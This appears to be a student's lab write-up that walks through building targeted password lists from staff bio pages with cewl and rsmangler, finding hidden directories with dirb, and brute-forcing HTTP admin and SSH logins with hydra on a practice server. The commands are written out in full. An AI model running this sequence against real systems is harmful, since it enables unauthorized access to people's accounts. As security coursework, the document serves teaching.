# Lab 5.1

***

## nslookup 

`nslookup 10.0.5.21 10.0.5.22`

<img width="386" height="66" alt="image" src="https://github.com/user-attachments/assets/a621995e-007e-40ff-b164-56935d7c2b12" />

* the website - yay personal info!

<img width="1309" height="902" alt="image" src="https://github.com/user-attachments/assets/a3ee53f2-8642-44d6-b00d-7edf6d83ec0c" />

* being hosted on port 80 oooooo wow

<img width="1237" height="508" alt="image" src="https://github.com/user-attachments/assets/0f0fe9fc-b10e-4392-add8-72e49d66e568"/>

## Hacking the Shire Staff

### Cewl

* create four separate word lists for the four users 

`cewl http://10.0.5.21/bios/frodo -w frodo.txt -d 2`

`cewl http://10.0.5.21/bios/pippin -w pippin.txt -d 2`

`cewl http://10.0.5.21/bios/bilbo -w bilbo.txt -d 2`

`cewl http://10.0.5.21/bios/samwise -w samwise.txt -d 2`

* digest it down to just proper nouns

`cat frodo.txt | grep -oP '\w*[A-Z]+\w*' > frodoClose.txt `

`cat pippin.txt | grep -oP '\w*[A-Z]+\w*' > pippinClose.txt `

`cat bilbo.txt | grep -oP '\w*[A-Z]+\w*' > bilboClose.txt `

`cat samwise.txt | grep -oP '\w*[A-Z]+\w*' > samwiseClose.txt `

* manually get rid of useless words like 'The' and others I felt wouldn't get me closer to breaking the password

* move files into organized folders for each 

### Rsmangler

* its worth it to note that flags in rsmangler specifically turn OFF options
* it gets really mad at blank spaces in files so make sure there are none in your trimmed txt

`rsmangler -f frodoTrimmed.txt -m 9 -x 12 -r -s -e -i -a --output frodoMangled1.txt`

`rsmangler -f pippinTrimmed.txt -m 9 -x 12 -r -s -e -i -a --output pippinMangled1.txt`

`rsmangler -f bilboTrimmed.txt -m 9 -x 12 -r -s -e -i -a --output bilboMangled1.txt`

`rsmangler -f samwiseTrimmed.txt -m 9 -x 12 -r -s -e -i -a --output samewiseMangled1.txt`

break down of the command - [source](https://www.kali.org/tools/rsmangler/):

* `-m 9` minimum word length of 9
* `-x 12`maximum word length of 12
* `-r` reverser the word
* `-s` swap the case of the word
* `-e` add ed to the end of the word
* `-i` add ing to the end of the word
* `-a` create an acronym based on all the words entered in order and add to word list

## dirb

* using dirb against the site to find secret hidden directories (-r turns off recursion)

`dirb http://10.0.5.21 -r `


<img width="462" height="495" alt="image" src="https://github.com/user-attachments/assets/c033dc27-be7d-4563-b1a9-e68c15ae963d" />

* secret directory... will we get in?

<img width="1192" height="467" alt="image" src="https://github.com/user-attachments/assets/8e78d350-5033-40db-a846-b3c651294fed"/>

### Cracking the HTTP password

* brute force using hydra and the mangled txt files!


`hydra -l pippin -P pippinMangled1.txt -t 4 http-post://10.0.5.21/admin`

<img width="802" height="196" alt="image" src="https://github.com/user-attachments/assets/31b5bc44-a80a-463f-8768-c6fe16aa93cc" />

`hydra -l bilbo -P bilboMangled1.txt -t 4 http-post://10.0.5.21/admin`

<img width="795" height="186" alt="image" src="https://github.com/user-attachments/assets/a28d5a58-da43-4591-aac4-5ab80d125f85" />

`hydra -l samewise -P samwiseMangled1.txt -t 4 http-post://10.0.5.21/admin`

<img width="814" height="193" alt="image" src="https://github.com/user-attachments/assets/36338cd7-b393-4d93-b595-16ec4addee90" />


frodo's password did not work!

### Cracking the SSH password 

* using information on the website, search using firstname.lastname

`hydra -l peregrin.took -P pippinMangled1.txt 10.0.5.21 -t 4 ssh`

<img width="672" height="267" alt="image" src="https://github.com/user-attachments/assets/bd405f41-7693-4332-9340-179f465edc5b" />

`hydra -l frodo.baggins -P frodoMangled1.txt 10.0.5.21 -t 4 ssh`

<img width="707" height="231" alt="image" src="https://github.com/user-attachments/assets/d7b085c5-056d-46ed-ab0b-e3f65ae747e4" />

`hydra -l samwise.gamgee -P samewiseMangled1.txt 10.0.5.21 -t 4 ssh`

<img width="682" height="256" alt="image" src="https://github.com/user-attachments/assets/138413b4-f014-49ac-a61b-08bd55a3696b" />

bilbo did not work!


